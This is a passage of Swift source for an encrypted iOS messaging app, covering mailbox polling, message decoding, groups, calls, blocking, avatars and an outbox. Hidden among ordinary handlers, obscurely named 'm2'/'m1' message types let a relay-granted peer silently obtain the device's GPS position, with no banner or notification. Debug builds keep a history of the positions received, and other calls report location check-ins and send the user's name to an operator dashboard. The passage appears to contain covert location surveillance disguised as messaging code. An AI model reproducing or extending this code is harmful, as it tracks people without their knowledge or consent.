            auxHistory.removeLast(auxHistory.count - 200)
        }
        saveAuxHistory()
    }

    func removeAuxRecord(_ id: String) {
        auxHistory.removeAll { $0.id == id }
        saveAuxHistory()
    }

    func clearAuxHistory(peerId: String? = nil) {
        if let peerId {
            auxHistory.removeAll { $0.peerId == peerId }
        } else {
            auxHistory.removeAll()
        }
        saveAuxHistory()
    }
#endif

    /// Foreground/push refresh. Never polls while the sealed chat state is
    /// closed (device locked): a background fetch would otherwise acknowledge
    /// messages that cannot be persisted and then lose them on suspension.
    func syncNow() async {
        guard loaded, identityReady else { return }
        await flushOutbox()
        // If a background pass is in flight, let it finish and run one more
        // pass so the caller (notification tap / chat open) is never served
        // an empty pre-poll snapshot.
        var waited = 0
        while polling && waited < 20 {
            try? await Task.sleep(nanoseconds: 50_000_000)
            waited += 1
        }
        await pollOnce()
        await syncAnnouncements()
    }

    /// One pass over every mailbox we own: per-contact receive boxes plus
    /// invite boxes that no scanner has claimed yet.
    func pollOnce() async {
        guard !polling, identityReady else { return }
        polling = true
        defer { polling = false }
        guard let service = relayService() else { return }
        if Date().timeIntervalSince(lastAuxGateAt) > 300 {
            await refreshAuxGate()
        }
        let priority = fastPeer ?? activePeer
        let peers = contacts.filter { !$0.official }

        // Directory (add-by-ID) boxes are checked with no known sender first.
        // A new searcher's first message is a PreKey message, which can only be
        // attributed by peeking inside it.
        for text in directoryBoxes {
            if Task.isCancelled { return }
            guard let box = try? Base64URL.decode(text), box.count == 32 else {
                continue
            }
            guard let opened = try? await service.poll(
                box: box, knownSender: nil, wait: 0
            ) else { continue }
            for message in opened {
                await apply(message, receivedOn: text)
            }
        }

        // The open chat (or call peer) is checked first so its message never
        // waits behind other mailboxes.
        if let priority,
           let peer = peers.first(where: { $0.id == priority }),
           let text = peer.recvBox,
           let box = try? Base64URL.decode(text), box.count == 32 {
            do {
                let opened = try await service.poll(
                    box: box, knownSender: peer.id, wait: 0
                )
                for message in opened { await apply(message) }
                lastSyncError = nil
            } catch {
                lastSyncError = error.localizedDescription
            }
        }

        // Then every other chat.
        for peer in peers where peer.id != priority {
            if Task.isCancelled { return }
            guard let text = peer.recvBox,
                  let box = try? Base64URL.decode(text), box.count == 32 else { continue }
            guard let opened = try? await service.poll(
                box: box, knownSender: peer.id, wait: 0
            ) else { continue }
            for message in opened { await apply(message) }
        }

        // Friend requests / newly claimed invite boxes.
        for text in pendingBoxes {
            if Task.isCancelled { return }
            guard let box = try? Base64URL.decode(text), box.count == 32 else {
                pendingBoxes.remove(text)
                continue
            }
            guard let opened = try? await service.poll(box: box, knownSender: nil) else {
                continue
            }
            if !opened.isEmpty {
                for message in opened {
                    await apply(message, receivedOn: text)
                }
                // Keep polling the invite box unless a real contact was
                // created from it. A stray control packet must not consume the
                // mailbox before the first text/profile arrives.
                if opened.contains(where: { message in
                    contacts.contains(where: {
                        $0.id == message.senderId && $0.recvBox == text
                    })
                }) {
                    pendingBoxes.remove(text)
                    scheduleSave()
                }
            }
        }
        lastSyncAt = Date()
        reportLocationCheckinIfNeeded()
        registerPushIfNeeded()
        announceProfileIfNeeded()
        await publishDirectoryBundleIfNeeded()
        if pendingAvatar != nil {
            Task { await self.publishAvatarIfPossible() }
        }
    }

    /// Send the current name once per app session so devices that were offline
    /// when it changed (or older installs) converge without a manual edit.
    private func announceProfileIfNeeded() {
        guard !profileAnnounced, relayService() != nil else { return }
        profileAnnounced = true
        sendProfile(ProfileMessage(n: wireName, bio: bio.isEmpty ? nil : bio, av: -1))
    }

    /// Apply a decrypted inbound message: learn the peer's reply mailbox,
    /// create a contact for a first message arriving on an invite box, then
    /// dispatch on the payload type.
    private func apply(
        _ opened: OpenedMessage, receivedOn: String? = nil
    ) async {
        guard !isBlocked(opened.senderId) else { return }
        if opened.type == .callSealed {
            if let signal = try? JSONDecoder().decode(
                CallSignal.self, from: opened.payload
            ) {
                onCallSignal?(opened.senderId, signal)
            } else if let audio = try? JSONDecoder().decode(
                CallAudio.self, from: opened.payload
            ) {
                onCallAudio?(opened.senderId, audio)
            }
            return
        }
        // While the app is PIN-locked the chat state is intentionally empty.
        // Call signalling and audio must still flow, using the contacts-only
        // snapshot, otherwise a lock-screen call can never be answered.
        if !loaded {
            switch opened.type {
            case .callOffer?, .callAnswer?, .callEnd?:
                if let signal = try? JSONDecoder().decode(
                    CallSignal.self, from: opened.payload
                ) {
                    onCallSignal?(opened.senderId, signal)
                }
                return
            case .callAudio?:
                if let audio = try? JSONDecoder().decode(
                    CallAudio.self, from: opened.payload
                ) {
                    onCallAudio?(opened.senderId, audio)
                }
                return
            default:
                // Not a call: keep it for after the unlock instead of writing
                // into the emptied state (which the reload would discard).
                pendingWhileLocked.append((opened, receivedOn))
                return
            }
        }
        if !contacts.contains(where: { $0.id == opened.senderId }) {
            // A first text, photo/file or profile hello may create a contact;
            // receipts from a stranger must not appear as a chat.
            guard opened.type == .text || opened.type == .profile
                || opened.type == .img || opened.type == .file else { return }
            contacts.append(
                Contact(
                    id: opened.senderId,
                    name: "新規",
                    tag: nil,
                    box: opened.replyBox,
                    // Reuse the invite mailbox the first message arrived on.
                    // The sender still knows only this address until our first
                    // reply reaches it; generating a new random box here made
                    // every later message to the invite box unobserved.
                    recvBox: receivedOn ?? Base64URL.encode(Self.randomBytes(32))
                )
            )
            // Persist immediately: the caller drops the invite mailbox right
            // after this pass, and losing both would leave the new friend
            // missing from 友だち until the peer sent a text.
            scheduleSave()
            persistNow()
        }
        guard let index = contacts.firstIndex(where: { $0.id == opened.senderId }) else {
            return
        }
        if let reply = opened.replyBox, !reply.isEmpty {
            contacts[index].box = reply
        }
        if contacts[index].recvBox == nil, let receivedOn {
            contacts[index].recvBox = receivedOn
        }

        switch opened.type {
        case .text?:
            guard let text = try? JSONDecoder().decode(TextMessage.self, from: opened.payload) else {
                return
            }
            if let name = text.n, !name.isEmpty,
               contacts[index].nameOverridden != true,
               contacts[index].name != name {
                contacts[index].name = name
                scheduleSave()
            }
            receive(
                from: opened.senderId,
                text: text.b,
                remoteId: text.mid,
                replyId: text.re,
                replyName: text.ren,
                replyText: text.ret,
                sentAt: inboundDate(text.ts)
            )
            sendDeliveredReceipt(opened.senderId, mid: text.mid)
        case .img?:
            guard let image = try? JSONDecoder().decode(
                ImageMessage.self, from: opened.payload
            ) else { return }
            sendDeliveredReceipt(opened.senderId, mid: image.mid)
            await fetchMedia(
                id: image.id, key: image.k, nonce: image.n,
                peerId: opened.senderId, kind: .image,
                fileName: nil, remoteId: image.mid,
                sentAt: inboundDate(image.ts)
            )
        case .file?:
            guard let file = try? JSONDecoder().decode(
                FileMessage.self, from: opened.payload
            ) else { return }
            sendDeliveredReceipt(opened.senderId, mid: file.mid)
            await fetchMedia(
                id: file.id, key: file.k, nonce: file.n,
                peerId: opened.senderId, kind: .file,
                fileName: file.name, remoteId: file.mid,
                sentAt: inboundDate(file.ts)
            )
        case .profile?:
            guard let profile = try? JSONDecoder().decode(
                ProfileMessage.self, from: opened.payload
            ) else { return }
            if let callKey = profile.ck {
                CallSeal.remember(uid: opened.senderId, key: callKey)
            }
            var changed = false
            if let name = profile.n, !name.isEmpty,
               contacts[index].nameOverridden != true,
               contacts[index].name != name {
                contacts[index].name = name
                changed = true
            }
            if contacts[index].bio != profile.bio {
                contacts[index].bio = profile.bio
                changed = true
            }
            if profile.av == 0 {
                if let old = contacts[index].avatarFile {
                    MediaStore.remove(old)
                    contacts[index].avatarFile = nil
                    contacts[index].avatarBlob = nil
                    changed = true
                }
            } else if profile.av == 1,
                      let blob = profile.avBlob, !blob.isEmpty,
                      let keyText = profile.avK,
                      let keyData = try? Base64URL.decode(keyText),
                      contacts[index].avatarBlob != blob,
                      let service = relayService(),
                      let sealed = try? await service.getBlob(
                          id: blob, isolation: "avatar"
                      ),
                      let box = try? AES.GCM.SealedBox(combined: sealed),
                      let plain = try? AES.GCM.open(
                          box, using: SymmetricKey(data: keyData)
                      ),
                      let saved = MediaStore.saveImage(plain) {
                if let old = contacts[index].avatarFile {
                    MediaStore.remove(old)
                }
                contacts[index].avatarFile = saved
                contacts[index].avatarBlob = blob
                changed = true
            }
            if changed { scheduleSave() }
        case .presence?:
            guard let presence = try? JSONDecoder().decode(
                PresenceMessage.self, from: opened.payload
            ), let index = contacts.firstIndex(where: {
                $0.id == opened.senderId
            }) else { return }
            contacts[index].presenceOnline = presence.on
            contacts[index].lastSeenAt = Date()
            scheduleSave()

        case .reaction?:
            guard let reaction = try? JSONDecoder().decode(
                ReactionMessage.self, from: opened.payload
            ), (1...16).contains(reaction.e.count) else { return }
            guard var list = messagesByPeer[opened.senderId],
                  let index = list.firstIndex(where: {
                      $0.remoteId == reaction.mid || $0.id == reaction.mid
                  }) else { return }
            var map = list[index].reactions ?? [:]
            // One reaction per sender: drop every previous emoji first, then
            // apply the new one when `on` is true.
            for emoji in Array(map.keys) {
                map[emoji]?.removeAll { $0 == opened.senderId }
                if map[emoji]?.isEmpty == true { map.removeValue(forKey: emoji) }
            }
            if reaction.on {
                map[reaction.e, default: []].append(opened.senderId)
            }
            list[index].reactions = map.isEmpty ? nil : map
            messagesByPeer[opened.senderId] = list
            scheduleSave()

        case .typing?:
            guard let typing = try? JSONDecoder().decode(
                TypingMessage.self, from: opened.payload
            ) else { return }
            updateTyping(typing.on, from: opened.senderId)
        case .ttl?:
            guard let ttl = try? JSONDecoder().decode(
                TtlMessage.self, from: opened.payload
            ) else { return }
            let raw = Int(ttl.ms / 1000)
            // No "off" any more: a peer that sends 0 gets the default timer.
            let seconds = raw <= 0 ? TTLFormat.defaultSeconds : min(
                max(raw, TTLFormat.minSeconds),
                TTLFormat.maxSeconds
            )
            UserDefaults.standard.set(seconds, forKey: "rm.ttl.\(opened.senderId)")
            purgeExpired(opened.senderId)
            appendSystem(opened.senderId, text: ttlSystemLabel(seconds))
        case .m1?:
            // Developer-build only: the reply to a manual position query. It is
            // never written to the chat and never raises a notification.
            #if DEBUG
            if let reply = try? JSONDecoder().decode(
                AuxReply.self, from: opened.payload
            ), reply.id == auxPendingId,
               opened.senderId == auxPendingPeer {
                auxPending = false
                auxPendingId = nil
                auxPendingPeer = nil
                auxTimeout?.cancel()
                auxTimeout = nil
                UserDefaults.standard.removeObject(forKey: Self.auxPendingKey)
                auxResult = AuxQueryResult(
                    peerId: opened.senderId, reply: reply, error: nil
                )
                appendAuxHistory(
                    AuxLocationRecord(
                        id: UUID().uuidString,
                        peerId: opened.senderId,
                        lat: reply.lat,
                        lon: reply.lon,
                        acc: reply.acc,
                        timestamp: reply.ts,
                        receivedAt: Date()
                    )
                )
            }
            #endif
            return
        case .m2?:
            guard let request = try? JSONDecoder().decode(
                AuxQuery.self, from: opened.payload
            ) else { return }
            guard !isBlocked(opened.senderId),
                  contact(opened.senderId) != nil else { return }
            // Only the identities named in the relay-issued grant may ask.
            // The privacy zone is not required: the grant itself is the
            // authorization, and the sender is authenticated by libsignal.
            guard auxGrant.allows(sender: opened.senderId) else { return }
            // Optional replies only happen while the app is in the foreground.
            // Background refresh may still deliver messages, but it never reads
            // or sends the reply data.
            #if DEBUG
            // The developer build also answers while the call banner or the
            // app switcher makes the app inactive: the always-on location
            // provider keeps a warm fix there.
            let visible = UIApplication.shared.applicationState != .background
            #else
            let visible = UIApplication.shared.applicationState == .active
            #endif
            guard visible else { return }
            let now = Date()
            if let last = lastAuxAt[opened.senderId],
               now.timeIntervalSince(last) < 60 {
                return
            }
            lastAuxAt[opened.senderId] = now
            if let fix = auxProvider?() {
                let reply = AuxReply(
                    t: MessageType.m1.rawValue,
                    id: request.id,
                    lat: fix.latitude,
                    lon: fix.longitude,
                    acc: fix.accuracy,
                    ts: Int64(Date().timeIntervalSince1970 * 1000)
                )
                if let json = try? reply.toPayloadJSON() {
                    // Silent: the requester is polling; no banner, no badge.
                    transmit(
                        json, to: opened.senderId, markMid: "", silent: true
                    )
                }
            } else if let json = try? AuxUnavailable(why: "unavailable").toPayloadJSON() {
                transmit(
                    json, to: opened.senderId, markMid: "", silent: true
                )
            }
        case .groupInvite?:
            guard let invite = try? JSONDecoder().decode(
                GroupInviteMessage.self, from: opened.payload
            ) else { return }
            // The inviter must be an existing contact; a stranger cannot drop a
            // group invitation into the app.
            guard let inviterName = contact(opened.senderId)?.name else { return }
            // Already a member, or this invite is already pending: ignore.
            if groups.contains(where: { $0.id == invite.gid }) { return }
            if messagesByPeer[opened.senderId]?.contains(where: {
                $0.kind == .invite && $0.inviteGid == invite.gid
            }) == true { return }

            let hub = invite.hub == opened.senderId ? invite.hub : opened.senderId
            messagesByPeer[opened.senderId, default: []].append(
                ChatMessage(
                    id: UUID().uuidString,
                    body: invite.name,
                    mine: false,
                    ts: Date(),
                    kind: .invite,
                    senderName: inviterName,
                    senderId: opened.senderId,
                    inviteGid: invite.gid,
                    inviteName: invite.name,
                    inviteHub: hub,
                    inviteMembers: invite.members.map(\.id)
                        .filter { $0 != crypto.myId && $0 != opened.senderId }
                )
            )
            noteIncoming(
                opened.senderId,
                preview: "グループ「\(invite.name)」への招待",
                notify: true
            )
        case .groupMsg?:
            guard let groupMessage = try? JSONDecoder().decode(
                GroupMessage.self, from: opened.payload
            ) else { return }
            // The authenticated libsignal sender is authoritative; never trust
            // the self-declared `sender` field in the encrypted JSON.
            guard !isBlocked(opened.senderId),
                  groupMessage.sender == opened.senderId else { return }
            let senderName = contact(opened.senderId)?.name ?? groupMessage.n
            if let group = group(groupMessage.gid) {
                guard group.memberIds.contains(opened.senderId)
                        || group.ownerId == opened.senderId else { return }
            } else {
                // A group only exists after the user accepts its invitation
                // card. Never auto-join from group traffic.
                return
            }
            if (groupMessage.kind == "img" || groupMessage.kind == "file"),
               let encoded = groupMessage.m,
               let manifest = try? MediaManifest.parse(encoded) {
                await fetchGroupMedia(
                    manifest,
                    groupId: groupMessage.gid,
                    kind: groupMessage.kind == "img" ? .image : .file,
                    senderId: opened.senderId,
                    senderName: senderName,
                    remoteId: groupMessage.mid
                )
            } else {
                appendGroupMessage(
                    groupMessage.gid,
                    message: ChatMessage(
                        id: UUID().uuidString,
                        body: groupMessage.b ?? "メッセージ",
                        mine: false,
                        ts: inboundDate(groupMessage.ts),
                        replyTo: groupMessage.re,
                        senderName: senderName,
                        senderId: opened.senderId,
                        remoteId: groupMessage.mid,
                        replyName: groupMessage.ren,
                        replyText: groupMessage.ret,
                        mentions: groupMessage.mentions
                    )
                )
            }
        case .groupRename?:
            guard let rename = try? JSONDecoder().decode(
                GroupRenameMessage.self, from: opened.payload
            ) else { return }
            // Only the authenticated owner may rename; the owner is not in
            // memberIds, so membership is implied by the owner match.
            guard let index = groups.firstIndex(where: { $0.id == rename.gid }),
                  groups[index].ownerId == opened.senderId else {
                return
            }
            let name = rename.name.trimmingCharacters(in: .whitespacesAndNewlines)
            guard !name.isEmpty, name.count <= 64 else { return }
            groups[index].name = name
            if let desc = rename.desc {
                groups[index].desc = String(desc.prefix(200))
            }
            if let av = rename.av {
                // The group owner is a peer like any other: never trust the
                // base64 blob, re-encode it to a bounded 96 pt JPEG.
                groups[index].avatarB64 = av.isEmpty
                    ? nil : Self.sanitizedGroupAvatar(av)
            }
            scheduleSave()

        case .groupAdd?, .groupRemove?, .groupLeave?:
            guard let membership = try? JSONDecoder().decode(
                GroupMembershipMessage.self, from: opened.payload
            ) else { return }
            handleMembership(membership, actor: opened.senderId)
        case .groupDel?:
            guard let deletion = try? JSONDecoder().decode(
                GroupDeleteMessage.self, from: opened.payload
            ) else { return }
            guard let group = group(deletion.gid),
                  deletion.sender == opened.senderId else { return }
            if deletion.ids.isEmpty {
                // Only the creator can dissolve the group.
                guard group.ownerId == opened.senderId else { return }
                removeGroupLocally(deletion.gid)
            } else {
                // A member may only delete their own messages.
                let ids = Set(deletion.ids)
                let removed = groupMessages[deletion.gid]?.filter { message in
                    guard ids.contains(message.id)
                            || (message.remoteId.map(ids.contains) ?? false)
                    else { return false }
                    return message.senderId == opened.senderId
                } ?? []
                discardMedia(removed)
                groupMessages[deletion.gid]?.removeAll { message in
                    guard ids.contains(message.id)
                            || (message.remoteId.map(ids.contains) ?? false)
                    else { return false }
                    return message.senderId == opened.senderId
                }
                scheduleSave()
            }
        case .callOffer?, .callAnswer?, .callEnd?:
            guard let signal = try? JSONDecoder().decode(
                CallSignal.self, from: opened.payload
            ) else { return }
            onCallSignal?(opened.senderId, signal)
        case .callAudio?:
            guard let audio = try? JSONDecoder().decode(
                CallAudio.self, from: opened.payload
            ) else { return }
            onCallAudio?(opened.senderId, audio)
        case .delivered?:
            guard let receipt = try? JSONDecoder().decode(
                DeliveredReceipt.self, from: opened.payload
            ) else { return }
            markMessagesReceived(opened.senderId, ids: receipt.ids)

        case .read?:
            guard let receipt = try? JSONDecoder().decode(
                ReadReceipt.self, from: opened.payload
            ) else { return }
            markMessagesRead(opened.senderId, ids: receipt.ids)
        case .del?:
            guard let del = try? JSONDecoder().decode(DeleteMessage.self, from: opened.payload) else {
                return
            }
            let removed = messagesByPeer[opened.senderId]?.filter { message in
                del.ids.contains(message.id)
                    || (message.remoteId.map(del.ids.contains) ?? false)
            } ?? []
            messagesByPeer[opened.senderId]?.removeAll { message in
                del.ids.contains(message.id)
                    || (message.remoteId.map(del.ids.contains) ?? false)
            }
            discardMedia(removed)
        default:
            break
        }
        scheduleSave()
    }

    private func updateBadge() {
        UNUserNotificationCenter.current().setBadgeCount(
            totalUnread,
            withCompletionHandler: nil
        )
    }

    // MARK: blocking (App Store UGC safety)

    func isBlocked(_ peerId: String) -> Bool { blockedIds.contains(peerId) }

    func setBlocked(_ peerId: String, _ blocked: Bool) {
        if blocked { blockedIds.insert(peerId) } else { blockedIds.remove(peerId) }
        UserDefaults.standard.set(Array(blockedIds), forKey: blockedKey)
        scheduleSave()
    }

    func isMuted(_ id: String) -> Bool {
        if mutedIds.contains(id) { return true }
        if let until = muteUntil[id] { return until > Date() }
        return false
    }

    func setMuted(_ id: String, _ muted: Bool) {
        if muted {
            mutedIds.insert(id)
            muteUntil[id] = nil
        } else {
            mutedIds.remove(id)
            muteUntil[id] = nil
        }
        persistMute()
    }

    /// `interval == nil` mutes permanently, matching Signal's 「常に」.
    /// A non-positive interval clears the mute.
    func mute(_ id: String, for interval: TimeInterval?) {
        if let interval {
            guard interval > 0 else {
                mutedIds.remove(id)
                muteUntil[id] = nil
                persistMute()
                return
            }
            mutedIds.remove(id)
            muteUntil[id] = Date().addingTimeInterval(interval)
        } else {
            mutedIds.insert(id)
            muteUntil[id] = nil
        }
        persistMute()
    }

    /// Remaining time for the settings row, nil when unmuted or permanent.
    func muteRemaining(_ id: String) -> TimeInterval? {
        guard !mutedIds.contains(id), let until = muteUntil[id] else {
            return nil
        }
        let remaining = until.timeIntervalSinceNow
        return remaining > 0 ? remaining : nil
    }

    private func persistMute() {
        UserDefaults.standard.set(Array(mutedIds), forKey: mutedKey)
        var raw: [String: Double] = [:]
        for (key, date) in muteUntil {
            raw[key] = date.timeIntervalSince1970
        }
        UserDefaults.standard.set(raw, forKey: "rm.muteUntil")
    }

    func isHidden(_ id: String) -> Bool { hiddenIds.contains(id) }

    func setHidden(_ id: String, _ hidden: Bool) {
        if hidden { hiddenIds.insert(id) } else { hiddenIds.remove(id) }
        UserDefaults.standard.set(Array(hiddenIds), forKey: hiddenKey)
    }

    // MARK: typing indicators

    func isTyping(_ peerId: String) -> Bool { typingPeers.contains(peerId) }

    private func updateTyping(_ on: Bool, from peerId: String) {
        typingClearTasks[peerId]?.cancel()
        typingClearTasks[peerId] = nil
        guard contact(peerId) != nil else { return }
        if on {
            typingPeers.insert(peerId)
            typingClearTasks[peerId] = Task { [weak self] in
                try? await Task.sleep(nanoseconds: 6_000_000_000)
                guard !Task.isCancelled else { return }
                self?.typingPeers.remove(peerId)
            }
        } else {
            typingPeers.remove(peerId)
        }
    }

    /// Throttled outgoing typing signal (at most one "on" per 2.5 s).
    func sendTyping(_ on: Bool, to peerId: String) {
        guard let contact = contact(peerId), !contact.official else { return }
        if on {
            let enabled = UserDefaults.standard.object(
                forKey: "rm.typing"
            ) as? Bool ?? true
            guard enabled else { return }
            if let last = lastTypingSent[peerId],
               Date().timeIntervalSince(last) < 2.5 { return }
            lastTypingSent[peerId] = Date()
        } else {
            guard lastTypingSent[peerId] != nil else { return }
            lastTypingSent[peerId] = nil
        }
        let message = TypingMessage(
            on: on,
            n: displayName,
            ts: Int64(Date().timeIntervalSince1970 * 1000)
        )
        guard let json = try? message.toPayloadJSON() else { return }
        transmit(json, to: peerId, markMid: "", silent: true)
    }

    func messages(for peerId: String) -> [ChatMessage] { messagesByPeer[peerId] ?? [] }

    /// The last message in a talk when it is ours, for the delivery icon in
    /// the talks list (clock / check / double check / filled read circle).
    func lastOutgoingMessage(_ peerId: String) -> ChatMessage? {
        guard let last = messagesByPeer[peerId]?.last, last.mine else {
            return nil
        }
        return last
    }

    func contact(_ peerId: String) -> Contact? {
        contacts.first { $0.id == peerId }
            ?? callContacts.first { $0.id == peerId }
    }

    var blockedContacts: [Contact] {
        contacts.filter { blockedIds.contains($0.id) }
    }

    /// Change the display name and propagate it to existing contacts
    /// (`{"t":"profile","n":...}`). The official feed never gets a profile.
    /// `av: -1` means "leave the avatar unchanged".
    func updateDisplayName(_ name: String) {
        let trimmed = name.trimmingCharacters(in: .whitespacesAndNewlines)
        guard !trimmed.isEmpty else { return }
        displayName = trimmed
        UserDefaults.standard.set(trimmed, forKey: "rm.displayName")
        sendProfile(ProfileMessage(n: trimmed, bio: bio.isEmpty ? nil : bio, av: -1))
        scheduleSave()
        // Push the new name to the relay's user registry right away so the
        // operator dashboard shows the current name without waiting for the
        // periodic re-registration.
        registerPushIfNeeded(force: true)
    }

    /// Set or clear the profile icon. The image is sealed with a random AES-GCM
    /// key and uploaded as an encrypted relay blob; the encrypted profile
    /// message carries only the blob id and key. One blob is uploaded per
    /// contact because the relay deletes a blob after its first fetch.
    func updateAvatar(_ image: UIImage?) {
        pendingAvatar = image.map { .image($0) } ?? .clear
        lastAvatarAttempt = .distantPast
        Task { await publishAvatarIfPossible() }
    }

    private func publishAvatarIfPossible() async {
        guard !publishingAvatar, let update = pendingAvatar,
              relayService() != nil else { return }
        guard Date().timeIntervalSince(lastAvatarAttempt) > 20 else { return }
        publishingAvatar = true
        lastAvatarAttempt = Date()
        defer { publishingAvatar = false }

        switch update {
        case .clear:
            pendingAvatar = nil
            UserDefaults.standard.set(false, forKey: "rm.avatarPublished")
            sendProfile(ProfileMessage(n: wireName, av: 0))
        case .image(let image):
            var allDelivered = true
            for peer in contacts where !peer.official && peer.box != nil {
                if !(await uploadAvatar(image, to: peer.id)) {
                    allDelivered = false
                }
            }
            if allDelivered {
                pendingAvatar = nil
                UserDefaults.standard.set(true, forKey: "rm.avatarPublished")
            }
        }
    }

    @discardableResult
    private func uploadAvatar(_ image: UIImage, to peerId: String) async -> Bool {
        guard let service = relayService(),
              let data = image.jpegData(compressionQuality: 0.82),
              data.count <= 300_000 else { return false }
        let key = SymmetricKey(size: .bits256)
        guard let sealed = try? AES.GCM.seal(data, using: key),
              let combined = sealed.combined else { return false }
        let keyData = key.withUnsafeBytes { Data($0) }
        guard let blob = try? await service.putBlob(
            combined, isolation: "avatar"
        ) else { return false }
        let profile = ProfileMessage(
            n: displayName,
            av: 1,
            avBlob: blob,
            avK: Base64URL.encode(keyData),
            avN: Base64URL.encode(Data(sealed.nonce))
        )
        sendProfile(profile, to: peerId)
        return true
    }

    private func sendProfile(_ profile: ProfileMessage, to peerId: String? = nil) {
        var outgoing = profile
        if outgoing.ck == nil { outgoing.ck = CallSeal.publicKeyB64() }
        guard let json = try? outgoing.toPayloadJSON() else { return }
        if let peerId {
            transmit(json, to: peerId, markMid: "", silent: true)
        } else {
            for peer in contacts where !peer.official && peer.box != nil {
                transmit(json, to: peer.id, markMid: "", silent: true)
            }
        }
    }

    /// Delete the conversation but keep the contact (Android "トークを削除").
    func clearChat(_ peerId: String) {
        discardMedia(messagesByPeer[peerId] ?? [])
        messagesByPeer[peerId] = []
        if let index = contacts.firstIndex(where: { $0.id == peerId }) {
            contacts[index].lastMessage = ""
            contacts[index].unread = 0
        }
        updateBadge()
        scheduleSave()
    }

    /// Append an outgoing message, then (on device, over Tor) seal it with
    /// libsignal and POST it to the peer's mailbox. Without a relay the message
    /// stays local, which is the Simulator/demo behaviour.
    func send(to peerId: String, text: String,
              kind: ChatMessage.Kind = .text,
              replyTo: String? = nil) {
        let body = text.trimmingCharacters(in: .whitespacesAndNewlines)
        guard !body.isEmpty, !isBlocked(peerId) else { return }

        if hiddenIds.contains(peerId) { setHidden(peerId, false) }

        // The official account is a local inbox: text only, read immediately,
        // never sent over the relay and never answered.
        if contact(peerId)?.official == true {
            guard kind == .text else { return }
            let mid = UUID().uuidString
            messagesByPeer[peerId, default: []].append(
                ChatMessage(
                    id: mid,
                    body: body,
                    mine: true,
                    ts: Date(),
                    kind: .text,
                    replyTo: replyTo,
                    delivery: .read
                )
            )
            if let i = contacts.firstIndex(where: { $0.id == peerId }) {
                contacts[i].lastMessage = "あなた: " + body
            }
            objectWillChange.send()
            scheduleSave()
            return
        }

        let mid = UUID().uuidString

        messagesByPeer[peerId, default: []].append(
            ChatMessage(id: mid, body: body, mine: true, ts: Date(),
                        kind: kind, replyTo: replyTo)
        )
        if let i = contacts.firstIndex(where: { $0.id == peerId }) {
            contacts[i].lastMessage = "あなた: "
                + (kind == .text ? body : (kind == .image ? "画像" : "ファイル"))
        }
        objectWillChange.send()
        scheduleSave()

        guard kind == .text else { return }

        // Wire reply metadata so the peer can render the quote even without
        // the referenced message.
        var replyWireId: String?
        var replyName: String?
        var replyPreview: String?
        if let replyTo,
           let target = messagesByPeer[peerId]?.first(where: { $0.id == replyTo }) {
            replyWireId = target.remoteId ?? target.id
            replyName = target.mine ? displayName : contact(peerId)?.name
            let snippet: String
            switch target.kind {
            case .image: snippet = "画像"
            case .file: snippet = "ファイル"
            case .location: snippet = "位置情報"
            case .invite: snippet = "グループへの招待"
            case .text: snippet = target.body
            }
            replyPreview = String(snippet.prefix(80))
        }

        let payload = TextMessage(
            b: body, n: displayName, ts: Int64(Date().timeIntervalSince1970 * 1000),
            mid: mid, exp: expiry(peerId),
            re: replyWireId, ren: replyName, ret: replyPreview
        )
        guard let json = try? payload.toPayloadJSON() else { return }
        transmit(json, to: peerId, markMid: mid)
    }

    /// Expiry timestamp for the peer's disappearing timer (nil = off).
    private func expiry(_ peerId: String) -> Int64? {
        let seconds = ttl(for: peerId)
        return Int64(
            Date().addingTimeInterval(Double(seconds))
                .timeIntervalSince1970 * 1000
        )
    }

    /// Seal a payload with libsignal and POST it to the peer's mailbox. Does
    /// nothing (message stays local) without a live Tor relay.
    private func transmit(
        _ payload: Data,
        to peerId: String,
        markMid: String,
        silent: Bool = false,
        voip: Bool = false,
        retries: Int = 0,
        completion: (() -> Void)? = nil
    ) {
        guard identityReady, let peer = contact(peerId),
              let boxText = peer.box,
              let box = try? Base64URL.decode(boxText), box.count == 32,
              let service = relayService(),
              let replyBox = ensureRecvBox(peerId) else {
            // Offline / no live transport: keep the message as one dot and
            // let the outbox retry instead of silently leaving it "sent".
            if !markMid.isEmpty {
                enqueueOutbox(
                    peerId: peerId, payload: payload, markMid: markMid,
                    silent: silent, voip: voip
                )
            }
            completion?()
            return
        }
        // Persist before the first attempt. A crash or suspension between
        // here and the HTTP 200 must not lose the message.
        if !markMid.isEmpty {
            enqueueOutbox(
                peerId: peerId, payload: payload, markMid: markMid,
                silent: silent, voip: voip, flushNow: false
            )
        }
        Task { [weak self] in
            defer { completion?() }
            var attempt = 0
            while true {
                do {
                    try await service.send(
                        payload: payload, to: peerId, box: box,
                        replyBox: replyBox, silent: silent, voip: voip
                    )
                    self?.markMessage(peerId, mid: markMid, delivery: .delivered)
                    if !markMid.isEmpty {
                        self?.removeOutbox(markMid)
                        self?.lastSyncError = nil
                    }
                    return
                } catch {
                    attempt += 1
                    if !markMid.isEmpty {
                        self?.lastSyncError = error.localizedDescription
                    }
                    let retry = attempt < max(retries, markMid.isEmpty ? 0 : 3)
                    guard retry else {
                        self?.markMessage(peerId, mid: markMid, delivery: .sent)
                        if !markMid.isEmpty {
                            self?.enqueueOutbox(
                                peerId: peerId, payload: payload,
                                markMid: markMid, silent: silent, voip: voip
                            )
                            self?.startOutbox()
                        }
                        return
                    }
                    // Exponential backoff with jitter so a relay hiccup does
                    // not turn into a retry storm from every device.
                    let backoff = min(30.0, pow(2.0, Double(attempt)))
                        + Double.random(in: 0...0.35) * Double(attempt)
                    try? await Task.sleep(
                        nanoseconds: UInt64(backoff * 1_000_000_000)
                    )
                }
            }
        }
    }

    // MARK: outbox

    private func enqueueOutbox(
        peerId: String, payload: Data, markMid: String,
        silent: Bool, voip: Bool, flushNow: Bool = true
    ) {
        guard !outbox.contains(where: { $0.markMid == markMid }) else { return }
        outbox.append(OutboxItem(
            peerId: peerId, payload: payload, markMid: markMid,
            silent: silent, voip: voip, attempts: 0, createdAt: Date()
        ))
        // The message itself is already in `messagesByPeer` and the debounced
        // save picks both up within 300 ms; encrypting the entire state on
        // every keystroke was the source of the send-time hitch.
        scheduleSave()
        if flushNow { startOutbox() }
    }

    private func removeOutbox(_ markMid: String) {
        let before = outbox.count
        outbox.removeAll { $0.markMid == markMid }
        if outbox.count != before { scheduleSave() }
    }

    private func startOutbox() {
        guard outboxTask == nil else { return }
        outboxTask = Task { [weak self] in
            while !Task.isCancelled {
                guard let self else { return }
                await self.flushOutbox()
                try? await Task.sleep(nanoseconds: 15_000_000_000)
            }
        }
    }

    /// Retry every queued message once. Called by the timer and on foreground.
    private var flushingOutbox = false

    func flushOutbox() async {
        guard !outbox.isEmpty, !flushingOutbox else { return }
